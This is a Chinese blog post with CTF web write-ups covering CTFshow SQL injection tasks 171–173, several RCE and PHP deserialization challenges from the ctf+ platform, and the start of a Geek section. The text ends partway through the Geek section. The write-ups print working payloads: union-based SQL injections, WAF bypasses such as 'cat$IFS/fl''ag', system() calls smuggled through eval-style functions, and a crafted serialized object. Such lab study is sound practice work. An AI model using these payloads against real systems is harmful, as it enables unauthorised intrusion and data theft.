---
title: "2026年11月第1周周报"
date: 2026-11-07
published: 2026-11-07
description: "本周 CTF Web 刷题记录：CTFshow SQL 注入 171–173 题、ctf+ 平台 RCE 与反序列化 5 题、Geek 平台保卫玉米与 ezpop 等 5 题，含完整解题思路与 payload 复盘。"
category: "学习记录"
series: "周报"
seriesOrder: 1
tags: [周报]
image: ./images/cover3.jpg
---
<!-- 章节导航条：放在文章最开头，方便在 VS Code 预览和站内快速跳章。
     注：主题的文章卡片（#post-container.card-base）带 overflow:hidden，站内无法真正吸顶；
     VS Code 的 Markdown 预览里 sticky 生效，站内则固定显示在文章开头。 -->
<div style="position:sticky;top:0;z-index:30;display:flex;flex-wrap:nowrap;gap:0.5rem;align-items:center;overflow-x:auto;padding:0.55rem 0.6rem;margin:0 0 1.25rem;background:color-mix(in srgb, Canvas 86%, transparent);border:1px solid color-mix(in srgb, CanvasText 16%, transparent);border-radius:0.75rem;backdrop-filter:blur(8px);-webkit-backdrop-filter:blur(8px);font-size:0.85rem;line-height:1;">
<span style="flex:none;font-weight:700;color:CanvasText;opacity:0.7;padding:0 0.25rem;">题目导航</span>
<a href="#kali-study" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;font-weight:700;text-decoration:none;white-space:nowrap;background:color-mix(in srgb, #38bdf8 18%, transparent);border:1px solid color-mix(in srgb, #38bdf8 45%, transparent);">📊 Kali学习进度</a>
<a href="#pentest-report" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;font-weight:700;text-decoration:none;white-space:nowrap;background:color-mix(in srgb, #fb923c 18%, transparent);border:1px solid color-mix(in srgb, #fb923c 45%, transparent);">🛡️ 渗透测试</a>
<a href="#171题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">171题</a>
<a href="#172题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">172题</a>
<a href="#173题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">173题</a>
<a href="#第-1-题-web-rce-命令执行-终端特殊字符" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">第 1 题 Web RCE 命令执行 终端特殊字符</a>
<a href="#第-2-题-web-rce-php-代码执行函数" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">第 2 题 Web RCE PHP 代码执行函数</a>
<a href="#第-3-题-web-rce-7-字符限制命令执行" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">第 3 题 Web RCE 7 字符限制命令执行</a>
<a href="#第-4-题-web-基础-token-验证-base64" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">第 4 题 Web 基础 Token 验证-Base64</a>
<a href="#第-5-题-web-反序列化-php-反序列化" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">第 5 题 Web 反序列化 PHP 反序列化</a>
<a href="#一保卫玉米" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">一.保卫玉米</a>
<a href="#二ezphp文件写入漏洞" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">二.ezphp(文件写入漏洞)</a>
<a href="#三-术之尽头" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">三 术之尽头</a>
<a href="#四-丹特丽安の書架藏书检索" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">四 丹特丽安の書架（藏书检索）</a>
<a href="#五-ezpop" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">五 ezpop</a>
<a href="#78题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">78题</a>
<a href="#79题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">79题</a>
<a href="#80题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">80题</a>
<a href="#81题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">81题</a>
<a href="#82题条件竞争文件包含" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">82题(条件竞争文件包含)</a>
<a href="#geek" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">Geek</a>
<a href="#ez_phar" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">ez_phar</a>
<a href="#大蒜哥" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">大蒜哥</a>
<a href="#ctfshow-php特性" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">ctfshow php特性</a>
<a href="#89-正则简单题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">89 正则（简单题）</a>
<a href="#90简单题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">90（简单题）</a>
<a href="#91" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">91</a>
<a href="#92简单题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">92（简单题）</a>
<a href="#93简单题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">93（简单题）</a>
<a href="#94" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">94</a>
<a href="#95简单题" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">95（简单题）</a>
<a href="#96" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">96</a>
<a href="#97" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">97</a>
<a href="#98" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">98</a>
<a href="#99" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">99</a>
<a href="#151基础" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">151（基础）</a>
<a href="#152" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">152</a>
<a href="#153" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">153</a>
<a href="#154" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">154</a>
<a href="#156" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">156</a>
<a href="#157" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">157</a>
<a href="#158" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">158</a>
<a href="#159" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">159</a>
<a href="#五邻里交换所-php2shell" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">五.邻里交换所 php2shell</a>
<a href="#六hyw工业-docx-元数据-xxe" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">六.hyw工业 DOCX 元数据 XXE</a>
<a href="#agent搭建训练本地与线上" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">agent搭建训练本地与线上</a>
<a href="#七2025新春挑战赛-入侵分析web-插件漏洞-cve-2020-25213" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">七.2025新春挑战赛-入侵分析（Web-插件漏洞 CVE-2020-25213）</a>
<a href="#八极客大挑战-2023-web-n00b_uploadweb-文件上传-rce" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">八.极客大挑战 2023 web-n00b_Upload（Web-文件上传 RCE）</a>
<a href="#九ctfshow-web4web-文件包含-lfi" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">九.ctfshow web4（Web-文件包含 LFI）</a>
<a href="#十ctfshow-web7web-sql注入-union-联合注入" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">十.ctfshow web7（Web-SQL注入 UNION 联合注入）</a>
<a href="#十一ctfshow-红包题第六弹web-条件竞争-toctou" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">十一.ctfshow 红包题第六弹（Web-条件竞争 TOCTOU）</a>
<a href="#316" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">316</a>
<a href="#317" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">317</a>
<a href="#318" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">318</a>
<a href="#319" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">319</a>
<a href="#ctfextract--trim--phpinput" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">ctf+：extract + trim + php://input</a>
<a href="#捕鱼达人-fishjoydasctf" style="flex:none;padding:0.35rem 0.6rem;border-radius:0.5rem;background:rgba(128,128,128,0.14);font-weight:600;text-decoration:none;white-space:nowrap;">捕鱼达人 fishjoy（DASCTF）</a>
</div>


# php学习文档&&wp

***
## 目录

- [一.CTFshow SQL](#一ctfshow-sql)
  - [171 题](#171题)
  - [172 题](#172题)
  - [173 题](#173题)
- [二.ctf+](#二ctf)
  - [第 1 题 Web RCE 命令执行 终端特殊字符](#第-1-题-web-rce-命令执行-终端特殊字符)
  - [第 2 题 Web RCE PHP 代码执行函数](#第-2-题-web-rce-php-代码执行函数)
  - [第 3 题 Web RCE 7 字符限制命令执行](#第-3-题-web-rce-7-字符限制命令执行)
  - [第 4 题 Web 基础 Token 验证 Base64](#第-4-题-web-基础-token-验证-base64)
  - [第 5 题 Web 反序列化 PHP 反序列化](#第-5-题-web-反序列化-php-反序列化)
- [三.Geek](#三geek)
  - [一.保卫玉米](#一保卫玉米)
  - [二.ezphp（文件写入漏洞）](#二ezphp文件写入漏洞)
  - [三.术之尽头](#三-术之尽头)
  - [四.丹特丽安の書架（藏书检索）](#四-丹特丽安の書架藏书检索)
  - [五.ezpop](#五-ezpop)
- [四.CTFshow](#四ctfshow)
  - [文件包含漏洞](#文件包含漏洞)
  - [PHP 伪协议（Wrapper）学习笔记](#php-伪协议wrapper学习笔记)
  - [78 题](#78题)
  - [79 题](#79题)
  - [80 题](#80题)
  - [81 题](#81题)
  - [82 题（条件竞争文件包含）](#82题条件竞争文件包含)
  - [Geek · ezupload](#geek)
- [WEEK4](#week4)
  - [ez_phar](#ez_phar)
  - [大蒜哥](#大蒜哥)
  - [ctfshow php特性](#ctfshow-php特性)
  - [89 正则（简单题）](#89-正则简单题)
  - [90（简单题）](#90简单题)
  - [91](#91)
  - [92（简单题）](#92简单题)
  - [93（简单题）](#93简单题)
  - [94](#94)
  - [95（简单题）](#92简单题)
  - [96](#96)
  - [97](#97)
- [WEEK5](#week5)
  - [151（基础）](#151基础)
  - [152](#152)
  - [153](#153)
  - [154](#154)
  - [156](#156)
  - [157](#157)
  - [158](#158)
  - [159](#159)
  - [五.邻里交换所 php2shell](#五邻里交换所-php2shell)
  - [六.hyw工业 DOCX 元数据 XXE](#六hyw工业-docx-元数据-xxe)
  - [agent搭建训练本地与线上](#agent搭建训练本地与线上)
- [WEEK6](#week6)
  - [七.2025新春挑战赛-入侵分析（Web-插件漏洞 CVE-2020-25213）](#七2025新春挑战赛-入侵分析web-插件漏洞-cve-2020-25213)
  - [八.极客大挑战 2023 web-n00b_Upload（Web-文件上传 RCE）](#八极客大挑战-2023-web-n00b_uploadweb-文件上传-rce)
  - [九.ctfshow web4（Web-文件包含 LFI）](#九ctfshow-web4web-文件包含-lfi)
  - [十.ctfshow web7（Web-SQL注入 UNION 联合注入）](#十ctfshow-web7web-sql注入-union-联合注入)
  - [十一.ctfshow 红包题第六弹（Web-条件竞争 TOCTOU）](#十一ctfshow-红包题第六弹web-条件竞争-toctou)
- [WEEK7](#week-7)
  - [XSS专练](#xss专练)
  - [316](#316)
  - [317](#317)
  
  - [318](#318)
  - [319](#319)
    - [ctf+：extract + trim + php://input](#ctfextract--trim--phpinput)
    - [捕鱼达人 fishjoy（DASCTF）](#捕鱼达人-fishjoydasctf)
- [WEEK8](#week-8)
  - [Kali学习进度](#kali-study)
  - [渗透测试](#pentest-report)

---
#  一.CTFshow SQL 
## 171题
![alt text](./images/weekly/image.png)
1.**关键过滤**：`username != 'flag'` —— 说明数据库里**有个用户叫 flag**，但直接被过滤，正常查询**查不到它**。flag 很可能就藏在这条记录里

### 2.联合查询：**原理**：`union select` 能在原查询结果后面**再附加一段你自己写的查询**，而这第二段查询**不受** `username !='flag'` 的限制

### 3.%23是#在url的编码.

### 4.这段 `".$_GET['id']."` 是 PHP 的**字符串拼接**，正是漏洞的 "罪魁祸首"。

### 5.username !='flag'(username=flag被过滤了)
 id = '".$_GET['id']."' limit 1;";(对应)
 ...id = '  +  用户输入  +  ' limit 1;
 
### 6.`$_GET['id']` 是什么
 `$_GET` 是 PHP 的**超全局数组**，专门存 **URL 里 `?` 后面的参数**。
 ![](./images/weekly/image-1.png)

### 7.![alt text](./images/weekly/image-2.png)
 - **左边**：`username!='flag'` 且 `id=1` → 查出 admin（正常用户）
- **右边**：`username='flag'` → 把 flag 行也**拉进来**

因为 `OR`，**只要右边成立**（用户名是 flag），这行就会被选中 → 绕过了 `!=flag` 的排除。

**一句话**：`and` 要求两边都成立（收紧），`or` 只要一边成立（放宽）。出题人用 `!=flag and` 想挡住你，你用一个 `or username='flag'` 把 "后门" 打开，flag 就溜出来了。



### <font color="red">8.综上</font>
```
$sql = "select username,password from user where 
username !='flag' and id = '".$_GET['id']."' limit 1;";
```
".$_GET['id']."是一个注入点，用户输入的id会在这里
先用1'将前面的username !='flag' and id = '1'闭合后面的就变成了代码sql可以被机器执行。
再用or绕过and前面的过滤
![alt text](./images/weekly/image-3.png)
where (username !='flag' and id='1')   OR   (username='flag')

最后构造成的payload：1' or username=flag %23
要用#(也就是%23注释掉)' limit 1;"
否则多出来的 `'` 让引号不配对 → **SQL 语法错误**，整个查询失败。
![alt text](./images/weekly/image-4.png)

---

## 172题
### 1.![alt text](./images/weekly/image-5.png)
```
$sql = "select username,password from ctfshow_user2 where username !='flag' and id = '".$_GET['id']."' limit 1;";
```
### 2.由题我们可以得知：用户输入依旧是在".$_GET['id']."被拼接进代码。此题直接查flag用户拿到密码是不行的被过滤了。

### 3.因为有了//检查结果是否有flag
```
    if($row->username!=='flag'){
      $ret['msg']='查询成功';
    }
```
所以传统的or，and已经不能绕过！flag了
### 4.**<font color="red">因此要用联合查询(union),他的使用准则是</font>**
      1. **前后两条 select，列数量必须一样**
原查询查几列，union 后面也必须写相同列数。
例：原语句 `select username,password` 2 列，后面也要 2 个字段。
2. **对应位置的数据类型尽量兼容**
第一列对第一列、第二列对第二列，类型差别太大可能报错。
3. **默认 UNION 自动去重；UNION ALL 不去重，速度更快**
CTF 注入一般用 `union select` 就行，不需要 all。
4. **union 是拼接两个查询的结果集，不是把条件拼在一起**
前后是两条独立查询，where 条件互不干扰。
5. **想只显示后面注入的结果：让前面查询查不到数据**
常用 `id=-1`，前面返回空，页面只会输出我们构造的数据。
6. **limit 只作用于离它最近的那一条 select，不是全局**
如果要限制 union 整体结果，要给整个语句加括号。
7. **order by 排序也是作用整个合并后的结果集**


> 一句话速记：**列数相等、位置对齐、类型兼容；前句置空，只看我们的数据**



### 5.所以先用-1'闭合前面的查询让前面查询查不到信息(因为题目数据库里无-1=id)

### 6.后面按照他给的select格式写得出select 'hack' union,password from ctfshow_user2 where username='flag'



### 7.因为后面有' limit 1;";
- 而其作用；**只取出满足条件的第 1 条数据**
前面写 `-1' union select ...`，闭合之后，`limit 1` 挂在原来的查询上，不影响我们构造的查询需要构造and'1'='1闭合
<font color="red">1. 逻辑上：`A and 恒真`，结果就等于 A。**不会改变前面 `username='flag'` 的筛选效果**。
2. 主要目的是**闭合 SQL 语法**：
前面我们用单引号把语句打开了，末尾用 `and '1'='1` 把剩下多余的引号给对上，防止语法报错。</font>
![alt text](./images/weekly/image-6.png)
- `$row->username`：取出这一行里面 username 字段的值
- 代码判断：如果这一行的 username **不是 flag**，才正常返回数据给页面
- 如果 `$row->username` 等于 flag，就不返回数据，flag 被拦截



  
### 8.在 SQL 里，**带单引号的字符串常量，写在 select 后面，就会原样输出**，不从数据表读取。

(1)SQL 的 `select` 不光可以查表里面的字段，还可以直接写常量、数字、字符串，直接当成一列结果输出。

(2)where username='flag'去找表里满足这个条件的**那一行**（找到 username 是 flag 的记录）

(3)select 'hack',password找到了之后，**不要把这行原本的 username 拿出来**，我要输出我指定的内容：
第一列输出常量 `hack`，第二列输出**那一行的** password。
![alt text](./images/weekly/image-7.png)

---

## 173题
### 1.**`hex()` 是 MySQL 自带函数**，在数据库执行 SQL 的时候就完成转换了。
(我们做题的 ctfshow 靶机服务器上面都有装Mysql故而mysql函数我们可以直接用)

### 2.源码解释<font color="red">//检查结果是否有flag</font>
```
    if(!preg_match('/flag/i', json_encode($ret))){
      $ret['msg']='查询成功';
    }</font>
    (1) `json_encode()` 是 PHP 自带函数：**把 PHP 里面的数组 / 对象，转换成一串 JSON 格式的字符串**。
    (2)PHP 里的结果 `$ret` 是数组


    ps:$ret[
      "id"=>"2",
      "username"=>"hack",
      "password"=>"flag{abc}"
    ]
    经过json_encode($ret)变成字符串{"id":2,"username":"hack","password":"flag{abc}"}
```
### 3.<font color="red">**正则表达式（regex）**：是一套专门用来**描述文本匹配规则**的语言，用来告诉程序 “我要找什么样的文字”。</font>
本题的正则是'/flag/i'原理是
- 前后的 `/` 是正则的**分隔符**，标记规则的开头和结尾
- `flag`：代表要精准匹配这 4 个连续字母
- 末尾的 `i`：修饰符，意思是 **ignore（忽略大小写）**

举例子：
`/flag/i` 可以匹配：`flag`、`FLAG`、`Flag`、`fLaG`

### 4.`preg_match()` 是 PHP 的正则匹配函数。
语法 ==preg_match(正则规则, 被搜索的文本)==
本题==preg_match('/flag/i', json_encode($ret))==
所以如果有flag这会报错
```
!preg_match的意思是如果未有flag字样则$ret['msg']='查询成功';
```
### 5.<font color=blue>因为会查flag所以</font>
我们不能直接把 flag 放在返回结果里直接输出，要**绕开这个正则匹配**。
常用办法：`hex()` 编码，把 password 里的 flag 转成十六进制，结果里就不会出现 `flag` 这个字符串，避开正则。
### 6.其余与前两个题一样故payload：-1' union select 3,'hack',password from ctfshow_user3 where username='flag' and '1'='1
payload:-1' union select 3,'hack',hex(password) from ctfshow_user3 where username='flag' and '1'='1
<font color="red">因为flag形式是ctf{}里面没有flag故而可以不用hex,正则 `/flag/i` 只要在字符串里**找到这四个连续字母就算匹配成功**而flag是password在字符串里</font>

---


# 二.ctf+
## 第 1 题 Web RCE 命令执行 终端特殊字符
# 1.源码
```php
<?php
function hello_shell($cmd)
{
    if(preg_match("/flag| /", $cmd
)){
        die("WAF!"
);
    }
    system($cmd
);
}
isset($_GET['cmd']) ? hello_shell($_GET['cmd']) : null
;
highlight_file(__FILE__
);
?>
```
解析：(1)空格过滤：preg_match("/flag| /", ...) 拦截了空格字符
      (2) 关键字过滤：拦截了连续字符串 flag

### 2.<font color="red">补充知识点</font>
 - `$_GET['cmd']`：接收 URL `?` 后面名为 `cmd` 的查询参数
 - `isset()`：判断变量是否存在且不为 null，相当于"开关"
 - 三元运算符：`条件 ? 值A : 值B`（成立取 A，不成立取 B）
 - `function`：定义一段可重复调用的代码块
  

### 3.绕过思路（层级差异）

> WAF 在 PHP 层检查字符串，shell 在 bash 层做展开，两者看到的字符串不一样。

| 被过滤 | 绕过方法 | 原理 |
|--------|---------|------|
| 空格 ` ` | `$IFS` | bash 环境变量，默认值 = 空格+Tab+换行，展开后成为分隔符 |
| `flag` 连续串 | `fl''ag` | 单引号空串截断，正则看不到连续 flag，bash 拼回 flag |
### 4.构造payload
```
?cmd=cat$IFS/fl''ag
```
```c
成功原理：WAF 层看到：cat$IFS/fl''ag   ← 无空格、无连续 flag → 放行
bash 层执行：cat /flag        ← $IFS→空格，''→拼回 flag
```
```c
补充其他空格绕过方法
WAF 层看到：cat$IFS/fl''ag   ← 无空格、无连续 flag → 放行
bash 层执行：cat /flag        ← $IFS→空格，''→拼回 flag
cat</flag          # < 输入重定向，不需要空格
```
---
## 第 2 题 Web RCE PHP 代码执行函数
### 1.源码
```php
function hello_ctf($function, $content){
    global $flag;
    $code = $function . "(" . $content . ");";
    eval($code);
}

function start($act){
    $random_func = get_fun();   // 随机抽一个函数
    if($act == "r"){
        session_unset();        // 重置随机函数
        session_destroy();
    }
    if($act == "submit"){
        $user_content = $_POST['content'];
        hello_ctf($random_func, $user_content);
    }
}
```
### 2.解析
- 服务器从 10 个 PHP 函数中随机抽一个：`eval / assert / call_user_func / create_function / array_map / call_user_func_array / usort / array_filter / array_reduce / preg_replace`
- 把你的 `content` 拼进函数调用里用 `eval()` 执行
- flag 存在全局变量 `$flag`
(1)<font color="red">两种不同请求方式,作用不同</font>
```
GET  ?action=r        → 重置随机函数
POST ?action=submit   → 提交 content 参数
```
(2)<font color="blue">补充十个函数的解析</font>
### 各函数 Payload 对照表

| 抽到的函数 | Payload（content） | 原理 |
|-----------|-------------------|------|
| `eval` | `system("cat /flag")` | eval 直接执行字符串 |
| `assert` | `'system("cat /flag")'` | assert 把字符串当代码执行 |
| `call_user_func` | `'system','cat /flag'` | 第一个参数是函数名，后面是参数 |
| `call_user_func_array` | `'system',array('cat /flag')` | 第二个参数是参数数组 |
| `usort` | `$a=array('cat /flag',1),'system'` | 第一个参数必须是变量（按引用传递） |
| `preg_replace` | `'/a/e','system("cat /flag")','a'` | `/e` 修饰符把替换内容当代码执行 |
| `array_map` | `'system',array('cat /flag')` | 第一个是回调函数，第二个是数组 |
### 3.解题过程中我经常犯的错
- Session 不保持：Burp 没带 PHPSESSID cookie → 每次都是新函数。解决：先 GET 拿 cookie，再带同一 cookie 发 POST。
- GET/POST 搞混：GET 不会发送 body，必须用 POST。
- usort 按引用传递：第一个参数必须是变量，先  $a=array(...)  赋值
### 4.最终我所构成的payload(以usort为例)
```http
POST /?action=submit HTTP/1.1
Host: <目标域名>
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<session值>

content=$a=array('cat /flag',1),'system'
```
### 5.总结解题思路
1. 看源码拼接： call_user_func( 我们的content ) 
2. 查手册： call_user_func(函数名, 参数1, 参数2...) 
3. 目标是执行  system('cat /flag')  → 填  'system','cat /flag' 
---
## 第 3 题 Web RCE 7 字符限制命令执行
### 1.源码
```php
function hello_shell($cmd){
    if(preg_match("/flag| /", $cmd)){
        die("WAF!");
    }
    system($cmd);
}

isset($_GET['cmd']) ? hello_shell($_GET['cmd']) : null;

highlight_file(__FILE__);


?>
```
### 2.解析
- <font color="red">命令长度被限制在 7 个字符以内</font>(从题目可得7 characters RCE)
- 需要找到正确的参数名
### 3.解题思路
1. **找参数名**：依次试 `?cmd=`、`?c=`、`?x=` 等，直到 `?1=ls` 成功列出文件
   - 参数名是 `1`（服务器写死的）
2. **查看目录**：`?1=ls` 显示当前目录有 `2` 和 `index.php`
3. **读 2 文件**：`?1=cat 2` 输出 `5`，不是 flag
4. **去根目录找**：`?1=cat /f*` 输出 flag
### 4.构造payload
```c
?1=cat%20/f*
```
### 5.解析
- 1  = 参数名
- cat /f*  = 6 个字符（c-a-t-空格-/-f-*）
-  /f*  = 根目录下以 f 开头的文件（通配符  *  匹配到  /flag ）
### 6.<font color="red">我踩过的坑</font>
- URL 里不能写原始空格，要编码成  %20 ，否则返回  400 Bad Request 
- 参数名不对会报 too long，要先确认正确的参数名
---
## 第 4 题 Web 基础 Token 验证-Base64
### 1.源码

```php
if (isset($_GET['token'])) {
    $token = $_GET['token'];
    if (base64_decode($token) === 'guest') {
        echo "flag{...}";
    }
}
```
### 2.解析
- Base64 编码/解码
- `base64_decode()` 把传入的 token 解码后与 `guest` 比较

### Payload

```
?token=Z3Vlc3Q=
```

- `Z3Vlc3Q=` 是 `guest` 的 Base64 编码
- 服务器解码后等于 `guest` → 输出 flag

### 3.思路

```
我们要传的值 = base64_encode("guest") = Z3Vlc3Q=
服务器：base64_decode(Z3Vlc3Q=) = guest === guest → 通过
```

---
## 第 5 题 Web 反序列化 PHP 反序列化
### 1.源码
```php
<?php
include("flag.php");
highlight_file(__FILE__);

class mylogin{
    var $user;
    var $pass;

    function __construct($user,$pass){
        $this->user=$user;
        $this->pass=$pass;
    }

    function login(){
        if ($this->user=="daydream" and $this->pass=="ok"){
            return 1;
        }
    }
}

$a = unserialize($_GET['param']);
if($a->login())
{
    echo $flag;
}
?>
```
### 2.解析
- PHP 序列化 / 反序列化
- `unserialize()` 把用户可控的字符串还原成对象（反序列化漏洞）

### (1)构造思路

1. 看类定义：类名 `mylogin`，属性 `$user`、`$pass`
2. 看验证条件：`$user == "daydream"` 且 `$pass == "ok"`
3. 构造一个属性满足条件的对象并序列化

### (2)序列化字符串

```
O:7:"mylogin":2:{s:4:"user";s:8:"daydream";s:4:"pass";s:2:"ok";}
```
拆解：

| 部分 | 含义 |
|------|------|
| `O:7:"mylogin":2:` | Object，类名 mylogin（7字符），2 个属性 |
| `s:4:"user"` | 属性名 user（4字符） |
| `s:8:"daydream"` | 属性值 daydream（8字符） |
| `s:4:"pass"` | 属性名 pass（4字符） |
| `s:2:"ok"` | 属性值 ok（2字符） |
### (3)用 PHP 代码生成（熟悉工具）

```php
<?php
class mylogin {
    var $user;
    var $pass;
}
$obj = new mylogin();
$obj->user = "daydream";
$obj->pass = "ok";
echo serialize($obj);
?>
```

输出即上述序列化字符串。注意：要在能执行 PHP 的在线工具（如 onlinephp.io / tool.lu/php）里跑，把类定义、对象创建、serialize 都写进代码，而不是把代码当字符串喂给工具。

---

## 三.Geek

### 由于接下来会大量用控制台构造fetch请求发送payload所以简介一下
```text
fetch
  （目标地址：网址(参数名)+配置(用什么方法、传什么数据;)==放一个 "能骗过校验、还能执行代码" 的地址。）
{
  
  method: 'POST',
  headers: {'Content-Type':'application/x-www-form-urlencoded'},
  body: 'cmd=...'
}
<font color="red">析：配置可以不写
不写第二个配置：默认发起 **GET 请求**
